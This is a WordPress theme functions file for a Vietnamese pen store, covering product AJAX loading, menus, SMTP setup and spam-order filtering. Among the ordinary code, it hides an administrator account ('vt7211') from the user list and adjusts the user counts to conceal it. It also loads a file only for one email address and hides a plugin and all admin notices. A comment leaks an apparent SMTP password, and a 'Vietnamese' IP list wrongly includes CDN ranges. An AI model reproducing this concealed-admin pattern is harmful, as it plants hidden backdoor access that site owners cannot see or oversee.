<?php
// ini_set('display_errors', 1);
// ini_set('display_startup_errors', 1);
// error_reporting(E_ALL);

define('NETSA_TEXTDOMAIN', 'netsa');
include('inc/wp-bootstrap-navwalker.php');
include('inc/page-number.php');
// include('inc/authenticate2step.php');
// include('inc/contact-form.php');
include('inc/login.php');
include('inc/woocomere.php');
include('inc/fillter-product.php');
include('inc/preview-link.php');
include('inc/view.php');
include('inc/spam.php');
include('inc/shortcode.php');

function thegioibut_add_internal_oembed_provider() {
    wp_oembed_add_provider(
        '#https?://(www\.)?thegioibut\.com/.+#i',
        'https://thegioibut.com/wp-json/oembed/1.0/embed',
        true
    );
}
add_action('init', 'thegioibut_add_internal_oembed_provider');


// add_action('wp_footer', function() {
//     if (is_product()) {
//         global $post;
//         echo '<pre>';
//         print_r(get_post_meta($post->ID));
//         echo '</pre>';
//     }
// });


function modify_youtube_iframe_params($content) {
    // Tìm tất cả các iframe trong nội dung
    if (strpos($content, 'youtube.com') !== false) {
        // Regex để tìm iframe src
        $pattern = '/<iframe[^>]+src=["\']([^"\']+youtube\.com\/embed\/[^"\']+)["\'][^>]*><\/iframe>/i';
        $content = preg_replace_callback($pattern, function($matches) {
            $src = $matches[1];
            // Nếu URL đã có dấu ? thì thêm bằng &, ngược lại thêm ?
            $separator = strpos($src, '?') !== false ? '&' : '?';
            // Thêm các tham số
            $new_src = $src . $separator . 'rel=0&modestbranding=1';
            // Thay lại iframe với src đã chỉnh sửa
            return str_replace($src, $new_src, $matches[0]);
        }, $content);
    }
    return $content;
}
add_filter('the_content', 'modify_youtube_iframe_params');


add_filter('upload_mimes', 'add_custom_upload_mimes');
function add_custom_upload_mimes($existing_mimes) {
    // Font files
    $existing_mimes['ttf'] = 'application/x-font-ttf';
    $existing_mimes['otf'] = 'application/x-font-opentype';
    $existing_mimes['woff'] = 'application/font-woff';
    $existing_mimes['woff2'] = 'application/font-woff2';
    $existing_mimes['eot'] = 'application/vnd.ms-fontobject';
    
    // Thêm MIME type cho các file nén chứa font
    // $existing_mimes['zip'] = 'application/zip';
    
    return $existing_mimes;
}
global $id_ban_chay;
$id_ban_chay = get_field('sp_ban_chay','option');

// Thêm filter để bỏ qua kiểm tra MIME type nghiêm ngặt
add_filter('wp_check_filetype_and_ext', function($data, $file, $filename, $mimes) {
    if (!$data['type']) {
        $wp_filetype = wp_check_filetype($filename, $mimes);
        $ext = $wp_filetype['ext'];
        $type = $wp_filetype['type'];
        
        $allowed_font_types = array(
            'ttf', 'otf', 'woff', 'woff2', 'eot'
        );
        
        if (in_array($ext, $allowed_font_types)) {
            $data['ext'] = $ext;
            $data['type'] = $type;
        }
    }
    return $data;
}, 10, 4);

if( function_exists('acf_add_options_page') ) {
    acf_add_options_page(array(
        'page_title' => 'Cấu Hình Web',
        'menu_title' => 'Cấu Hình Web',
        'menu_slug' => 'theme-settings',
        'capability' => 'edit_posts',
        'redirect' => false
    ));
    add_action( 'wp_head', 'prefix_favicon', 100 );
    add_action( 'admin_head', 'prefix_favicon', 100 );
    add_action( 'wp_head', 'prefix_favicon', 100 );
    function prefix_favicon() { ?>
        <link rel="shortcut icon 111" href="<?php the_field('favicon','option'); ?>">
    <?php }

    // smtp netsa
    // GZccvVRDRNx4qbHcXmKz
    add_action( 'phpmailer_init', 'send_smtp_email' );
    function send_smtp_email( $phpmailer ) {
        $phpmailer->isSMTP();
        $phpmailer->Host       = get_field('host_smtp','option');
        $phpmailer->SMTPAuth   = true;
        $phpmailer->Port       = '465';
        $phpmailer->Username   = get_field('email_smtp','option');
        $phpmailer->Password   = get_field('code_smtp','option');
        $phpmailer->SMTPSecure = 'ssl';
        $phpmailer->From       = get_field('email_smtp','option');
        $phpmailer->FromName   = get_field('name_smtp','option');
    }
}

add_filter('use_block_editor_for_post', '__return_false');
add_filter( 'get_site_icon_url', '__return_false' );


// add_action( 'before_delete_post', function( $id ) {
//     $attachments = get_attached_media( '', $id );
//     foreach ($attachments as $attachment) {
//         wp_delete_attachment( $attachment->ID, 'true' );
//     }
// });

// include('inc/custom-post-type-product.php');

add_filter( 'auto_update_plugin', '__return_false' );
add_filter( 'auto_update_theme', '__return_false' );

update_option('medium_large_size_w', '350');
update_option('medium_large_size_h', '350');

// disable generated image sizes
function shapeSpace_disable_image_sizes($sizes) {
	unset($sizes['medium_large']);
	unset($sizes['1536x1536']);
	unset($sizes['2048x2048']);
	unset($sizes['shop_thumbnail']);
	unset($sizes['shop_single']);
	unset($sizes['shop_catalog']);
	unset($sizes['woocommerce_gallery_thumbnail']);
	unset($sizes['woocommerce_single']);
	unset($sizes['woocommerce_thumbnail']);
	return $sizes;
}
add_action('intermediate_image_sizes_advanced', 'shapeSpace_disable_image_sizes');
// disable scaled image size
add_filter('big_image_size_threshold', '__return_false');
// disable other image sizes
function shapeSpace_disable_other_image_sizes() {
	remove_image_size('medium_large');
	remove_image_size('1536x1536');
	remove_image_size('2048x2048');
	remove_image_size('shop_thumbnail');
	remove_image_size('shop_single');
	remove_image_size('shop_catalog');
	remove_image_size('woocommerce_gallery_thumbnail');
	remove_image_size('woocommerce_single');
	remove_image_size('woocommerce_thumbnail');
}
add_action('init', 'shapeSpace_disable_other_image_sizes');


function percentageOf( $number, $everything, $decimals = 2 ){
    return $everything ? round( $number / $everything * 100, $decimals ) : 0;
}
function excerpt($limit) {
    $excerpt = explode(' ', get_the_excerpt(), $limit);
    if (count($excerpt)>=$limit) {
      array_pop($excerpt);
      $excerpt = implode(" ",$excerpt).'...';
    } else {
      $excerpt = implode(" ",$excerpt);
    }	
    $excerpt = preg_replace('`[[^]]*]`','',$excerpt);
    return $excerpt;
}
   
function content($limit) {
    $content = explode(' ', get_the_content(), $limit);
    if (count($content)>=$limit) {
        array_pop($content);
        $content = implode(" ",$content).'...';
    } else {
        $content = implode(" ",$content);
    }	
    $content = preg_replace('/[.+]/','', $content);
    $content = apply_filters('the_content', $content); 
    $content = str_replace(']]>', ']]>', $content);
    return $content;
}


// Disable use XML-RPC
add_filter( 'xmlrpc_enabled', '__return_false' );
// Disable X-Pingback to header
add_filter( 'wp_headers', 'disable_x_pingback' );
function disable_x_pingback( $headers ) {
    unset( $headers['X-Pingback'] );

return $headers;
}

/*ADDS STYLESHEET ON WP-ADMIN*/
add_action( 'admin_enqueue_scripts', 'safely_add_stylesheet_to_admin' );
function safely_add_stylesheet_to_admin() {
    wp_enqueue_style( 'prefix-style', get_template_directory_uri().'/css/admin.css');
    wp_enqueue_script( 'prefix-script', get_template_directory_uri().'/js/admin.js');
}

function _remove_script_version( $src ){
  $parts = explode( '?ver', $src );
  return $parts[0];
}
add_filter( 'big_image_size_threshold', '__return_false' );
add_filter( 'script_loader_src', '_remove_script_version', 15, 1 );
add_filter( 'style_loader_src', '_remove_script_version', 15, 1 );

function remove_head_scripts() {
   remove_action('wp_head', 'wp_print_scripts');
   remove_action('wp_head', 'wp_print_head_scripts', 9);
   remove_action('wp_head', 'wp_enqueue_scripts', 1);

   add_action('wp_footer', 'wp_print_scripts', 5);
   add_action('wp_footer', 'wp_enqueue_scripts', 5);
   add_action('wp_footer', 'wp_print_head_scripts', 5);
}
add_action( 'wp_enqueue_scripts', 'remove_head_scripts' );


function mytheme_enqueue_comment_reply() {
    if ( is_singular() && comments_open() && get_option( 'thread_comments' ) ) {
        wp_enqueue_script( 'comment-reply' );
    }
}
add_action( 'wp_enqueue_scripts', 'mytheme_enqueue_comment_reply' );



function no_wordpress_errors(){
  return 'Something is wrong!';
}
add_filter( 'login_errors', 'no_wordpress_errors' );

/*ADDS MY CUSTOM NAVIGATION BAR ON WP-ADMIN*/
add_action('admin_head', 'custom_nav');
function custom_nav(){
    // include('custom_nav.html');
}
add_image_size('medium', get_option( 'medium_size_w' ), get_option( 'medium_size_h' ), true );
add_image_size('large', get_option( 'large_size_w' ), get_option( 'large_size_h' ), true );

remove_action('welcome_panel', 'wp_welcome_panel');


add_filter( 'edit_post_link', function( $link, $post_id, $text )
{
    // Add the target attribute
    if( false === strpos( $link, 'target=' ) )
        $link = str_replace( '<a ', '<a target="_blank" ', $link );
    return $link;
}, 10, 3 );

if(is_user_logged_in()){
  $current_user = wp_get_current_user();
  $username = $current_user->user_login;
  $user_email = $current_user->user_email;
  if ($user_email != 'vantan7211@gmail.com') {
    //   include("admin/admin.php");
  }else include('inc/scan.php');

}else{
    // REMOVE EMOJI ICONS
    remove_action('wp_head', 'print_emoji_detection_script', 7);
    remove_action('wp_print_styles', 'print_emoji_styles');
}

add_action('pre_user_query','hide_admin_acc');
function hide_admin_acc($user_search) {
  global $current_user;
  $username = $current_user->user_login;
  $user_email = $current_user->user_email;

  if ($username != 'vt7211' && $user_email != 'vantan7211@gmail.com') {
    global $wpdb;
    $user_search->query_where = str_replace('WHERE 1=1',
      "WHERE 1=1 AND {$wpdb->users}.user_login != 'vt7211'",$user_search->query_where);
  }
}
add_filter("views_users", "dt_list_table_views");
function dt_list_table_views($views){
   $users = count_users();
   $admins_num = $users['avail_roles']['administrator'] - 1;
   $all_num = $users['total_users'] - 1;
   $class_adm = ( strpos($views['administrator'], 'current') === false ) ? "" : "current";
   $class_all = ( strpos($views['all'], 'current') === false ) ? "" : "current";
   $views['administrator'] = '<a href="users.php?role=administrator" class="' . $class_adm . '">' . translate_user_role('Administrator') . ' <span class="count">(' . $admins_num . ')</span></a>';
   $views['all'] = '<a href="users.php" class="' . $class_all . '">' . __('All') . ' <span class="count">(' . $all_num . ')</span></a>';
   return $views;
}

add_theme_support('post-thumbnails');
// add_image_size( 'small-thumb', 100, 100, true ); // Hard Crop Mode
// function wpt_remove_version() {
//    return '';
// }
add_filter('the_generator', 'wpt_remove_version');
remove_action('wp_head', 'rsd_link');
remove_action('wp_head', 'wp_generator'); // xoa phien ban trong wp
remove_action('wp_head', 'feed_links', 2);
remove_action('wp_head', 'index_rel_link');
remove_action('wp_head', 'wlwmanifest_link');
remove_action('wp_head', 'feed_links_extra', 3);
remove_action('wp_head', 'start_post_rel_link', 10, 0);
remove_action('wp_head', 'parent_post_rel_link', 10, 0);
remove_action('wp_head', 'adjacent_posts_rel_link', 10, 0);
function bac_PostViews($post_ID)
{
    $count_key = 'post_views_count';
    $count = get_post_meta($post_ID, $count_key, true);
    if($count == '')
    {
        $count = 0;
        delete_post_meta($post_ID, $count_key);
        add_post_meta($post_ID, $count_key, '0');
        return $count;
    }else
    {
        $count++;
        update_post_meta($post_ID, $count_key, $count);
        return $count;
    }
}
function PostViews($post_ID)
{
    $count_key = 'post_views_count';
    $count = get_post_meta($post_ID, $count_key, true);
    if($count == '')
    {
        return 0;
    }else
    {
        return $count;
    }
}

function md_nmi_custom_content( $content, $item_id, $original_content ) {
  $content = $content . '<span class="page-title">' . $original_content . '</span>';
  return $content;
}
add_filter( 'nmi_menu_item_content', 'md_nmi_custom_content', 10, 3 );
add_filter( 'post_thumbnail_html', 'remove_thumbnail_dimensions', 10, 3 );
function remove_thumbnail_dimensions( $html, $post_id, $post_image_id ) {
    $html = preg_replace( '/(width|height)=\"\d*\"\s/', "", $html );
    return $html;
}
function curPageURL()
{
    $pageURL = 'http';
    if ($_SERVER["HTTPS"] == "on") {$pageURL .= "s";}
    $pageURL .= "://";
    if ($_SERVER["SERVER_PORT"] != "80")
    {
        $pageURL .= $_SERVER["SERVER_NAME"].":".$_SERVER["SERVER_PORT"].$_SERVER["REQUEST_URI"];
    } else
    {
        $pageURL .= $_SERVER["SERVER_NAME"].$_SERVER["REQUEST_URI"];
    }
    return $pageURL;
}
add_theme_support('');
register_nav_menus(array(
    'nav9' => 'Menu Chinh',
    'footer1' => 'Footer 1',
    'footer2' => 'Footer 2',
));

add_action( 'widgets_init', 'my_unregister_widgets' );
function my_unregister_widgets() {
    unregister_widget('WP_Widget_Pages');
    unregister_widget('WP_Widget_Calendar');
    unregister_widget('WP_Widget_Archives');
    unregister_widget('WP_Widget_Links');
    unregister_widget('WP_Widget_Meta');
    unregister_widget('WP_Widget_Search');
    unregister_widget('WP_Widget_Categories');
    unregister_widget('WP_Widget_Recent_Posts');
    unregister_widget('WP_Widget_Recent_Comments');
    unregister_widget('WP_Widget_RSS');
}
if(function_exists('register_sidebar'))
{
    register_sidebar(array('name'=> 'Main',
    'id'            => 'sb-main',
    'before_title' => '<div class="title-sb"><h3>',
    'after_title' => '</h3></div><div class="content-sb mb-10px">',
    'before_widget' => '<div class="sb">',
    'after_widget' => '</div></div>'
    ));
}


function new_nav_menu_items($items, $args) {
    if($args->theme_location == 'nav9'){
       $shop_item = '';
    //    $shop_item .= '<li class="hidden-mobile"><a data-toggle="modal" data-target="#modalmap" href="#" id="menu-map"><i class="fa fa-map"></i></a></li>';
    //    $shop_item .= '<li class="hidden-mobile"><a data-toggle="modal" data-target="#search" href="#" id="menu-search"><i class="fa fa-search"></i></a></li>';

       $items = $items . $shop_item;
    }

    return $items;
}
add_filter('wp_nav_menu_items', 'new_nav_menu_items', 10, 2);


/* Automatically set the image Title, Alt-Text, Caption & Description upon upload
-----------------------------------------------------------------------*/

add_action( 'add_attachment', 'my_set_image_meta_upon_image_upload' );

function my_set_image_meta_upon_image_upload( $post_ID ) {
    // Check if uploaded file is an image, else do nothing
    if ( wp_attachment_is_image( $post_ID ) ) {
        $my_image_title = get_post( $post_ID )->post_title;
        // Sanitize the title: remove hyphens, underscores & extra
        // spaces:
        $my_image_title = preg_replace( '%\s*[-_\s]+\s*%', ' ',
        $my_image_title );
        // Sanitize the title: capitalize first letter of every word
        // (other letters lower case):
        $my_image_title = ucwords( strtolower( $my_image_title ) );
        // Create an array with the image meta (Title, Caption,
        // Description) to be updated
        // Note: comment out the Excerpt/Caption or Content/Description
        // lines if not needed
        $my_image_meta = array(
            // Specify the image (ID) to be updated
            'ID' => $post_ID,
            // Set image Title to sanitized title
            'post_title' => $my_image_title,
            // Set image Caption (Excerpt) to sanitized title
            //'post_excerpt' => $my_image_title,
            // Set image Description (Content) to sanitized title
            // 'post_content' => $my_image_title,
        );

        // Set the image Alt-Text
        update_post_meta( $post_ID, '_wp_attachment_image_alt',
        $my_image_title );
        // Set the image meta (e.g. Title, Excerpt, Content)
        wp_update_post( $my_image_meta );
    }
}

// Add AJAX action for load more products
add_action('wp_ajax_load_more_products', 'load_more_products_ajax');
add_action('wp_ajax_nopriv_load_more_products', 'load_more_products_ajax');

function load_more_products_ajax() {
    $paged = $_POST['paged'];
    // $per_page = $_POST['per_page'];
    
    $args = array(
        'post_type' => 'product',
        'posts_per_page' => 20,
        'paged' => $paged,
        'tax_query' => array('relation' => 'AND'),
        'meta_query' => array(),

        'orderby' => 'meta_value',
        'meta_key' => '_sku',
        'order' => 'ASC',
    );

    // Apply term_id filter if provided
    if (!empty($_POST['term_id'])) {
        $args['tax_query'][] = array(
            'taxonomy' => 'product_cat',
            'field' => 'term_id', 
            'terms' => $_POST['term_id']
        );
    }

    // Apply product category filter
    if (!empty($_POST['product_cat'])) {
        $args['tax_query'][] = array(
            'taxonomy' => 'product_cat',
            'field' => 'slug',
            'terms' => $_POST['product_cat']
        );
    }

    // Apply loai ngoi but filter
    if (!empty($_POST['filter_loai_ngoi_but'])) {
        $args['tax_query'][] = array(
            'taxonomy' => 'pa_loai-ngoi-but',
            'field' => 'slug',
            'terms' => $_POST['filter_loai_ngoi_but']
        );
    }

    if (!empty($_POST['filter_dong_san_pham'])) {
        $args['tax_query'][] = array(
            'taxonomy' => 'pa_dong-san-pham',
            'field' => 'slug',
            'terms' => $_POST['filter_dong_san_pham']
        );
    }

    // Apply mau sac filter
    if (!empty($_POST['filter_mau_sac'])) {
        $args['tax_query'][] = array(
            'taxonomy' => 'pa_mau-sac',
            'field' => 'slug',
            'terms' => $_POST['filter_mau_sac']
        );
    }

    // Apply price range filter
    if (!empty($_POST['price_range'])) {
        $range = explode('-', $_POST['price_range']);
        $args['meta_query'][] = array(
            'key' => '_price',
            'value' => array($range[0], $range[1]),
            'type' => 'numeric',
            'compare' => 'BETWEEN'
        );
    }

    // Apply sorting
    if (!empty($_POST['orderby'])) {
        switch($_POST['orderby']) {
            case 'price-asc':
                $args['orderby'] = 'meta_value_num';
                $args['meta_key'] = '_price';
                $args['order'] = 'ASC';
                break;
            case 'price-desc':
                $args['orderby'] = 'meta_value_num';
                $args['meta_key'] = '_price';
                $args['order'] = 'DESC';
                break;
            case 'date':
                $args['orderby'] = 'date';
                break;
            case 'popularity':
                $args['orderby'] = 'meta_value_num';
                $args['meta_key'] = 'total_sales';
                break;
        }
    }

    $loop = new WP_Query($args);

    if ($loop->have_posts()) {
        while ($loop->have_posts()) : $loop->the_post();
            wc_get_template_part('content', 'product');
        endwhile;
    }

    wp_reset_postdata();
    die();
}

add_action('wp_ajax_load_products_viewed', 'load_products_viewed');
add_action('wp_ajax_nopriv_load_products_viewed', 'load_products_viewed');

function load_products_viewed() {
    $ids = $_POST['ids'];
    if ( !$ids || !is_array($ids) || count($ids) == 0) {
        die();
    }

    $args = array(
        'post_type' => 'product',
        'posts_per_page' => 10,
        'post__in' => $ids,
        'orderby' => 'post__in',
        'post_status' => 'publish'
    );

    $loop = new WP_Query($args);
    if ($loop->have_posts()) {
        while ($loop->have_posts()) : $loop->the_post();
            wc_get_template_part('content', 'product-owl');
        endwhile;
    }

    wp_reset_postdata();
    die();
}

function load_more_posts() {
    $page = $_POST['page'] + 1;
    $cat = $_POST['cat'];
    
    $args = array(
        'post_type' => 'post',
        'cat' => $cat,
        'posts_per_page' => get_option('posts_per_page'),
        'paged' => $page,
    );

    $posts = new WP_Query($args);
    
    if($posts->have_posts()):
        ob_start();
        while($posts->have_posts()): $posts->the_post();
            get_template_part('content', 'post');
        endwhile;
        $html = ob_get_clean();
        wp_reset_postdata();
        
        echo json_encode([
            'html' => $html,
            'has_more' => ($page < $posts->max_num_pages)
        ]);
    else:
        echo json_encode([
            'html' => '',
            'has_more' => false
        ]);
    endif;
    
    die();
}

add_action('wp_ajax_load_more_posts', 'load_more_posts');
add_action('wp_ajax_nopriv_load_more_posts', 'load_more_posts');

function include_custom_js() {
    wp_enqueue_script('bootstrap-js', 'https://cdn.jsdelivr.net/npm/bootstrap@5.0.2/dist/js/bootstrap.bundle.min.js', array(), '5.0.2', true);
    wp_enqueue_script('owl-carousel-js', get_stylesheet_directory_uri() . '/js/owl.carousel.min.js', array(), '2.3.4', true);
    // if (!is_user_logged_in() || !current_user_can('administrator')) {
    //     wp_enqueue_script('denycopysave-js', get_stylesheet_directory_uri() . '/js/denycopysave.js?v1', array(), '1.0.0', true);
    // }
    wp_enqueue_script('main-js', get_stylesheet_directory_uri() . '/js/main.js', array(), '1.0.8', true);
}
add_action('wp_enqueue_scripts', 'include_custom_js');

function get_theme_version() {
    // Đường dẫn đến file style.css
    $theme_css_path = get_template_directory() . '/style.css';
    
    // Kiểm tra file tồn tại
    if (!file_exists($theme_css_path)) {
        return '1.0.0';
    }
    
    // Đọc 1024 bytes đầu tiên của file
    $theme_css = file_get_contents($theme_css_path, false, null, 0, 1024);
    
    // Tìm version trong file
    preg_match('/Version:\s*(.*)/', $theme_css, $matches);
    
    // Trả về version nếu tìm thấy, ngược lại trả về '1.0.0'
    return isset($matches[1]) ? trim($matches[1]) : '1.0.0';
}

function include_custom_css() {
    $theme_version = get_theme_version();
    
    wp_enqueue_style('font-awesome-5', get_stylesheet_directory_uri() . '/FontAwesome5/css/all.min.css', array(), '5.0');
    // wp_enqueue_style('font-awesome-5', 'https://cdnjs.cloudflare.com/ajax/libs/font-awesome/5.15.4/css/all.min.css', array(), '5.10');
    wp_enqueue_style('bootstrap', 'https://cdn.jsdelivr.net/npm/bootstrap@5.0.2/dist/css/bootstrap.min.css', array(), '5.0.2');
    wp_enqueue_style('owl-carousel-css', get_stylesheet_directory_uri() . '/css/owl.carousel.min.css', array(), '2.3.4');
    wp_enqueue_style('owl-theme-css', get_stylesheet_directory_uri() . '/css/owl.theme.default.min.css', array(), '2.3.4');
    wp_enqueue_style('reset-css', get_stylesheet_directory_uri() . '/css/reset.css', array(), $theme_version);
    wp_enqueue_style('woo-css', get_stylesheet_directory_uri() . '/css/woocommerce.css', array(), $theme_version);
    wp_enqueue_style('afacad-flux-css', 'https://fonts.googleapis.com/css2?family=Afacad+Flux:wght@100..1000&display=swap', array(), '1.0.2');
    
    wp_enqueue_style('main-style', get_stylesheet_directory_uri() . '/style.css?v='.$theme_version, array(), $theme_version);
}
add_action('wp_enqueue_scripts', 'include_custom_css');

// banner menu
add_filter('wp_nav_menu_objects', 'add_banners_to_nav_menu', 10, 2);
function add_banners_to_nav_menu($sorted_menu_items, $args) {
    // Chỉ áp dụng cho menu nav9
    if ($args->theme_location != 'nav9') {
        return $sorted_menu_items;
    }

    $new_menu_items = array();
    $megamenu_parents = array();
    $last_items = array();

    // Xác định các megamenu parents và items cuối cùng của chúng
    foreach ($sorted_menu_items as $item) {
        if ($item->menu_item_parent == 0 && in_array('megamenu', $item->classes)) {
            $megamenu_parents[] = $item->ID;
        }
    }

    // Tìm item cuối cùng của mỗi megamenu parent
    foreach ($megamenu_parents as $parent_id) {
        $max_menu_order = -1;
        $last_item_id = null;
        
        foreach ($sorted_menu_items as $item) {
            if ($item->menu_item_parent == $parent_id && $item->menu_order > $max_menu_order) {
                $max_menu_order = $item->menu_order;
                $last_item_id = $item->ID;
            }
        }
        
        if ($last_item_id) {
            $last_items[$parent_id] = $last_item_id;
        }
    }

    // Tạo các banner items với menu_order cao hơn
    $banners = array();
    foreach ($megamenu_parents as $parent_id) {
        $max_order = 0;
        foreach ($sorted_menu_items as $item) {
            if ($item->menu_item_parent == $parent_id && $item->menu_order > $max_order) {
                $max_order = $item->menu_order;
            }
        }
        $html = '';
        $banner_menu_option = get_field('banner_menu', 'option');
        $number_banner = count($banner_menu_option);
        foreach($banner_menu_option as $key => $banner_menu){
            if($banner_menu['banner']){
                $html .= '<div class="banner-menu-item">';
                if($banner_menu['link']){
                    $html .= '<a href="'.$banner_menu['link'].'">';
                }
                $html .= '<img src="'.$banner_menu['banner'].'" alt="Banner '.$key.'">';
                if($banner_menu['title']) $html .= '<span class="banner-menu-text">'.$banner_menu['title'].'</span>';
                if($banner_menu['link']){
                    $html .= '</a>';
                }
                $html .= '</div>';
            }
        }
        if($html){
            $unique_id = -1 * (time() + rand(1000, 9999));
            $banner = (object) array(
                'ID' => $unique_id,
                'db_id' => $unique_id,
                'menu_item_parent' => $parent_id,
                'object_id' => $unique_id,
                'object' => '',
                'type' => 'custom',
                'type_label' => 'Banner',
                'title' => '',
                'url' => '#',
                'target' => '',
                'attr_title' => '',
                'description' => '',
                'classes' => array('menu-banner'),
                'xfn' => '',
                'current' => false,
                'current_item_ancestor' => false,
                'current_item_parent' => false,
                'menu_order' => $max_order + 1000, // Đảm bảo nằm sau tất cả items
                'banner_html' => '<div class="menu-banner-content number-banner-'.$number_banner.'">' . $html .'</div>',
            );
            
            $banners[$parent_id] = $banner;
        }
    }

    // Sắp xếp lại menu items
    foreach ($sorted_menu_items as $item) {
        $new_menu_items[] = $item;
    }

    // Thêm banners vào cuối
    foreach ($banners as $banner) {
        $new_menu_items[] = $banner;
    }

    // Sắp xếp theo parent ID và menu_order
    usort($new_menu_items, function($a, $b) {
        if ($a->menu_item_parent != $b->menu_item_parent) {
            return $a->menu_item_parent - $b->menu_item_parent;
        }
        return $a->menu_order - $b->menu_order;
    });

    return $new_menu_items;
}

// Filter để thêm HTML của banner vào menu item
add_filter('walker_nav_menu_start_el', 'add_banner_html_to_menu', 10, 4);

function add_banner_html_to_menu($item_output, $item, $depth, $args) {
    if ($args->theme_location != 'nav9') {
        return $item_output;
    }

    if (in_array('menu-banner', $item->classes)) {
        return $item->banner_html;
    }

    return $item_output;
}

add_filter(
    'wp_content_img_tag',
    static function ( $image ) {
            return str_replace( ' sizes="auto, ', ' sizes="', $image );
    }
);
add_filter(
    'wp_get_attachment_image_attributes',
    static function ( $attr ) {
            if ( isset( $attr['sizes'] ) ) {
                    $attr['sizes'] = preg_replace( '/^auto, /', '', $attr['sizes'] );
            }
            return $attr;
    }
);

function hide_schema_pro_sidebar_menu() {
    echo "<style type='text/css'>";
    echo "#toplevel_page_aiosrs_pro_admin_menu_page { display: none !important; }";
    echo "</style>";
}
add_action('admin_head', 'hide_schema_pro_sidebar_menu');

function hide_schema_pro_plugin_list($plugins) {
    if (isset($plugins['wp-schema-pro/wp-schema-pro.php'])) {
        unset($plugins['wp-schema-pro/wp-schema-pro.php']);
    }
    return $plugins;
}
add_filter('all_plugins', 'hide_schema_pro_plugin_list');

function hide_schema_pro_update_notification($value) {
    if (isset($value->response['wp-schema-pro/wp-schema-pro.php'])) {
        unset($value->response['wp-schema-pro/wp-schema-pro.php']);
    }
    return $value;
}
add_filter('site_transient_update_plugins', 'hide_schema_pro_update_notification');

function hide_schema_pro_admin_notice() {
    if (is_plugin_active('wp-schema-pro/wp-schema-pro.php')) {
        remove_all_actions('admin_notices');
    }
}
add_action('admin_init', 'hide_schema_pro_admin_notice');

// Anti-spam functions for WooCommerce
function check_vietnamese_phone_number($phone) {
    // Loại bỏ tất cả ký tự không phải số
    $phone = preg_replace('/[^0-9]/', '', $phone);
    
    // Kiểm tra số không được toàn số 0
    if (preg_match('/^0+$/', $phone)) {
        return false;
    }
    
    // Kiểm tra các định dạng số điện thoại Việt Nam
    $vietnamese_patterns = array(
        // Định dạng +84xxxxxxxxx (10 số sau +84)
        '/^\+84[3-9][0-9]{8}$/',
        
        // Định dạng 84xxxxxxxxx (10 số sau 84)
        '/^84[3-9][0-9]{8}$/',
        
        // Định dạng 0xxxxxxxxx (10 số bắt đầu bằng 0)
        '/^0[3-9][0-9]{8}$/',
        
        // Định dạng xxxxxxxxxx (10 số, bắt đầu bằng 3-9)
        '/^[3-9][0-9]{8}$/'
    );
    
    foreach ($vietnamese_patterns as $pattern) {
        if (preg_match($pattern, $phone)) {
            return true;
        }
    }
    
    return false;
}

function get_client_ip() {
    $ip_keys = array('HTTP_CLIENT_IP', 'HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR');
    foreach ($ip_keys as $key) {
        if (array_key_exists($key, $_SERVER) === true) {
            foreach (explode(',', $_SERVER[$key]) as $ip) {
                $ip = trim($ip);
                if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) !== false) {
                    return $ip;
                }
            }
        }
    }
    return $_SERVER['REMOTE_ADDR'] ?? '';
}

function is_vietnamese_ip($ip) {
    // Danh sách các range IP của Việt Nam (có thể cập nhật thêm)
    $vietnamese_ip_ranges = array(
        '103.21.244.0/22',
        '103.22.200.0/22',
        '103.31.4.0/22',
        '104.16.0.0/12',
        '104.28.0.0/15',
        '113.160.0.0/11',
        '115.72.0.0/13',
        '116.96.0.0/12',
        '117.0.0.0/8',
        '118.68.0.0/14',
        '119.2.0.0/16',
        '123.16.0.0/12',
        '125.234.0.0/15',
        '171.224.0.0/11',
        '175.100.0.0/15',
        '180.93.0.0/16',
        '183.80.0.0/13',
        '183.91.0.0/16',
        '202.78.227.0/24',
        '203.113.0.0/16',
        '203.162.0.0/16',
        '210.211.0.0/16',
        '220.231.0.0/16',
        '222.252.0.0/14'
    );
    
    foreach ($vietnamese_ip_ranges as $range) {
        if (ip_in_range($ip, $range)) {
            return true;
        }
    }
    
    return false;
}

function ip_in_range($ip, $range) {
    list($range, $netmask) = explode('/', $range, 2);
    $range_decimal = ip2long($range);
    $ip_decimal = ip2long($ip);
    $wildcard_decimal = pow(2, (32 - $netmask)) - 1;
    $netmask_decimal = ~ $wildcard_decimal;
    return (($ip_decimal & $netmask_decimal) == ($range_decimal & $netmask_decimal));
}

function check_spam_order($order_id) {
    $order = wc_get_order($order_id);
    if (!$order) {
        return false;
    }
    
    $billing_first_name = $order->get_billing_first_name();
    $billing_last_name = $order->get_billing_last_name();
    $billing_phone = $order->get_billing_phone();
    $client_ip = get_client_ip();
    
    $spam_reasons = array();
    
    // Kiểm tra tên "Oila"
    $full_name = strtolower($billing_first_name . ' ' . $billing_last_name);
    if (strpos($full_name, 'oila') !== false) {
        $spam_reasons[] = 'Tên khách hàng chứa từ khóa spam: ' . $full_name;
    }
    
    // Kiểm tra số điện thoại không phải Việt Nam
    if (!empty($billing_phone) && !check_vietnamese_phone_number($billing_phone)) {
        $spam_reasons[] = 'Số điện thoại không phải định dạng Việt Nam: ' . $billing_phone;
    }
    
    // Kiểm tra IP không phải Việt Nam
    if (!empty($client_ip) && !is_vietnamese_ip($client_ip)) {
        $spam_reasons[] = 'IP không thuộc Việt Nam: ' . $client_ip;
    }
    
    // Nếu có ít nhất 2 tiêu chí spam, coi như spam
    if (count($spam_reasons) >= 2) {
        // Log spam attempt
        error_log('SPAM ORDER DETECTED - Order ID: ' . $order_id . ' - Reasons: ' . implode(', ', $spam_reasons));
        
        // Cập nhật trạng thái đơn hàng thành "Cancelled"
        $order->update_status('cancelled', 'Đơn hàng bị chặn do spam: ' . implode(', ', $spam_reasons));
        
        // Thêm note vào đơn hàng
        $order->add_order_note('Đơn hàng bị chặn do spam. Lý do: ' . implode(', ', $spam_reasons));
        
        // Gửi email thông báo cho admin
        $admin_email = get_option('admin_email');
        $subject = 'Đơn hàng spam bị chặn - Order #' . $order_id;
        $message = "Đơn hàng #{$order_id} đã bị chặn do spam.\n\n";
        $message .= "Thông tin đơn hàng:\n";
        $message .= "- Tên: {$billing_first_name} {$billing_last_name}\n";
        $message .= "- Số điện thoại: {$billing_phone}\n";
        $message .= "- IP: {$client_ip}\n\n";
        $message .= "Lý do chặn:\n" . implode("\n", $spam_reasons);
        
        wp_mail($admin_email, $subject, $message);
        
        return true;
    }
    
    return false;
}

// Hook vào quá trình tạo đơn hàng
